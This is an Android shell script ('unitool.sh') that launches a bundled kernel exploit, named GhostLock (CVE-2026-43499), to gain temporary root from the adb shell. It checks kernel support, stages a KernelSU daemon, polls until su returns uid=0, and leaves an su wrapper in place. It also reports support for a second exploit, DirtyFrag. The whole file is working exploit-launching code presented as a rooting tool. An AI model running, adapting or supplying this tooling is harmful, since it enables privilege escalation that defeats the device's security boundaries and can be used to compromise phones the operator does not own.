#!/system/bin/sh
# unitool.sh - Temporary Root on the device itself, no PC and no app.
#
# Lives inside the unitool-ondevice bundle next to the binaries it drives:
#   temproot-cli  ghostlock  bootstrap  profiles/<uname -r>.glk1
#
# Run it as the shell user (adb shell from a PC, from another Android device
# over wireless debugging, or from the same device with Termux + android-tools):
#   sh unitool.sh check
#   sh unitool.sh run
#   sh unitool.sh su "id"
#   sh unitool.sh clean
#
# GhostLock (CVE-2026-43499) only: it is unprivileged and self-rooting.
# DirtyFrag needs the app's IpSecManager ESP session and cannot run from shell.

DIR=$(CDPATH= cd -- "$(dirname -- "$0")" && pwd)
TIMEOUT_POLLS=180
CORE_TIMEOUT=150
SU_TIMEOUT=5

say()  { printf '[*] %s\n' "$1"; }
warn() { printf '[!] %s\n' "$1"; }
die()  { printf '[x] %s\n' "$1"; exit 2; }

# su -c id bounded per attempt: a half-initialized ksud can leave sucompat
# answering slowly, and an unbounded call would hang the whole flow.
su_id() {
    if command -v timeout >/dev/null 2>&1; then
        timeout "$SU_TIMEOUT" su -c id 2>/dev/null
    else
        su -c id 2>/dev/null
    fi
}

kernel_release() { uname -r; }

prop() { getprop "$1"; }

find_ksud() {
    # the bundle ships a standalone ksud (embeds kernelsu.ko per KMI), so no
    # manager app is required; a manager is only a fallback.
    if [ -x "$DIR/ksud" ]; then
        printf '%s\n' "$DIR/ksud"
        return 0
    fi
    pkg=
    for candidate in me.weishu.kernelsu com.rifsxd.ksunext com.sukisu.ultra \
                     com.sukisu.kpm com.resukisu.resukisu; do
        apk=$(pm path "$candidate" 2>/dev/null | head -n 1)
        case $apk in
            package:*)
                apk=${apk#package:}
                libdir=${apk%/*}/lib/arm64
                for name in libksud.so ksud; do
                    if [ -f "$libdir/$name" ]; then
                        printf '%s\n' "$libdir/$name"
                        return 0
                    fi
                done
                ;;
        esac
    done
    # Forks that ship ksud under another package name.
    find /data/app -path '*/lib/arm64/libksud.so' 2>/dev/null | head -n 1
}

cmd_check() {
    kernel=$(kernel_release)
    abi=$(prop ro.product.cpu.abi)
    printf '* model: %s %s (Android %s)\n' "$(prop ro.product.manufacturer)" \
        "$(prop ro.product.model)" "$(prop ro.build.version.release)"
    printf '* abi: %s\n' "$abi"
    printf '* kernel: %s\n' "$kernel"
    if [ -e /dev/tr ]; then
        warn 'already hooked this boot - reboot before running'
    fi
    case $abi in
        arm64-v8a) ;;
        *) warn "arm64 required; this device reports $abi" ;;
    esac
    android=$(prop ro.build.version.release | sed 's/[^0-9].*//')
    branch=$(printf '%s' "$kernel" | sed -n 's/^\([0-9][0-9]*\.[0-9][0-9]*\)\..*/\1/p')
    printf 'DirtyFrag (CVE-2026-43284): '
    case "$android:$branch" in
        12:5.10|13:5.10|13:5.15|14:5.15|14:6.1|15:6.6|16:6.12|17:6.18)
            printf 'kernel SUPPORTED - Android %s branch %s (temproot-android%s-%s.ko)\n' \
                "$android" "$branch" "$android" "$branch"
            printf '  but the ESP session (IPsec SA) can only be opened by the app\n'
            printf '  (IpSecManager): run DirtyFrag from the Temporary Root app. This\n'
            printf '  shell flow uses GhostLock below.\n'
            ;;
        *)
            printf 'UNSUPPORTED - no module for Android %s kernel branch %s\n' \
                "${android:-?}" "${branch:-?}"
            ;;
    esac
    if [ -f "$DIR/profiles/$kernel.glk1" ]; then
        printf 'GhostLock (CVE-2026-43499): SUPPORTED - bundled profile for %s\n' "$kernel"
    else
        printf 'GhostLock (CVE-2026-43499): UNSUPPORTED - no bundled profile for %s\n' "$kernel"
        printf '  bundled kernels:\n'
        for p in "$DIR"/profiles/*.glk1; do
            printf '    %s\n' "$(basename "$p" .glk1)"
        done
    fi
    ksud=$(find_ksud)
    if [ -n "$ksud" ]; then
        case $ksud in
            "$DIR"/*) printf 'ksud: %s (bundled - no manager app needed)\n' "$ksud" ;;
            *) printf 'ksud: %s (from installed manager)\n' "$ksud" ;;
        esac
    else
        warn 'no ksud available: re-extract the bundle (it ships one) or install a KernelSU-family manager'
    fi
}

cmd_run() {
    kernel=$(kernel_release)
    case $(prop ro.product.cpu.abi) in
        arm64-v8a) ;;
        *) die "arm64-v8a required, device reports $(prop ro.product.cpu.abi)" ;;
    esac
    [ -e /dev/tr ] && die 'already hooked this boot - reboot the device and run again'
    for bin in temproot-cli ghostlock bootstrap; do
        [ -f "$DIR/$bin" ] || die "$bin missing next to unitool.sh (incomplete bundle)"
    done
    profile="$DIR/profiles/$kernel.glk1"
    [ -f "$profile" ] || die "no bundled GhostLock profile for kernel $kernel - unsupported device"

    ksud_src=$(find_ksud)
    [ -n "$ksud_src" ] || die 'no ksud available: re-extract the bundle (it ships one) or install a KernelSU-family manager'
    if [ "$ksud_src" != "$DIR/ksud" ]; then
        cp "$ksud_src" "$DIR/ksud" && chmod 755 "$DIR/ksud" \
            || die "cannot stage ksud from $ksud_src"
    fi

    cd "$DIR" || exit 2
    say "running GhostLock (CVE-2026-43499) on $kernel"
    # Background the core: its handoff runs `ksud late-load` synchronously and
    # some ksud builds never return, while root is already live at that point.
    # The verdict comes from polling su below, not from the core's exit code.
    if command -v timeout >/dev/null 2>&1; then
        GHOSTLOCK_HOME="$DIR" TMPDIR="$DIR" timeout "$CORE_TIMEOUT" \
            ./temproot-cli ghostlock "profiles/$kernel.glk1" &
    else
        GHOSTLOCK_HOME="$DIR" TMPDIR="$DIR" \
            ./temproot-cli ghostlock "profiles/$kernel.glk1" &
    fi
    core=$!

    say 'waiting for KernelSU to hand root to the shell'
    i=0
    dead=0
    rooted=0
    while [ $i -lt $TIMEOUT_POLLS ]; do
        i=$((i + 1))
        if [ $((i % 10)) -eq 0 ]; then
            say "still waiting (${i}s) - exploit output appears above"
        fi
        if su_id | grep -q 'uid=0'; then
            rooted=1
            break
        fi
        if ! kill -0 "$core" 2>/dev/null; then
            dead=$((dead + 1))
            [ "$dead" -gt 5 ] && break
        fi
        sleep 1
    done

    if [ "$rooted" -eq 1 ]; then
        kill "$core" 2>/dev/null
        sleep 2
        say "root verified: $(su_id)"
        printf '#!/system/bin/sh\nexec /system/bin/su "$@"\n' > "$DIR/su"
        chmod 755 "$DIR/su"
        printf '\n=== root is live - script complete ===\n'
        printf '  su -c "<cmd>"        granted by default for adb shell (no prompt)\n'
        printf '  sh unitool.sh su id  same thing via this script\n'
        printf '  su wrapper: %s/su\n' "$DIR"
        printf '  Apps: KernelSU enforces per-app grants in the kernel; allow them\n'
        printf '        once in the manager. Rebooting clears everything.\n'
        return 0
    fi

    kill "$core" 2>/dev/null
    wait "$core" 2>/dev/null
    rc=$?
    [ $rc -eq 0 ] || warn "GhostLock core exited with code $rc (0 = success, 124 = timed out)"
    die 'root did not come up within the timeout; reboot the device and retry'
}

cmd_su() {
    [ $# -gt 0 ] || die 'usage: sh unitool.sh su "<command>"'
    su -c "$*"
}

cmd_clean() {
    rm -f "$DIR/ksud.sh" "$DIR/su"
    say 'staged su/ksud.sh removed; the bundle (incl. bundled ksud) is untouched'
}

case $# in
    0) set -- run ;;
esac
case $1 in
    check) shift; cmd_check "$@" ;;
    run)   shift; cmd_run "$@" ;;
    su)    shift; cmd_su "$@" ;;
    clean) shift; cmd_clean "$@" ;;
    *) printf 'usage: sh unitool.sh [check|run|su "<cmd>"|clean]\n'; exit 2 ;;
esac
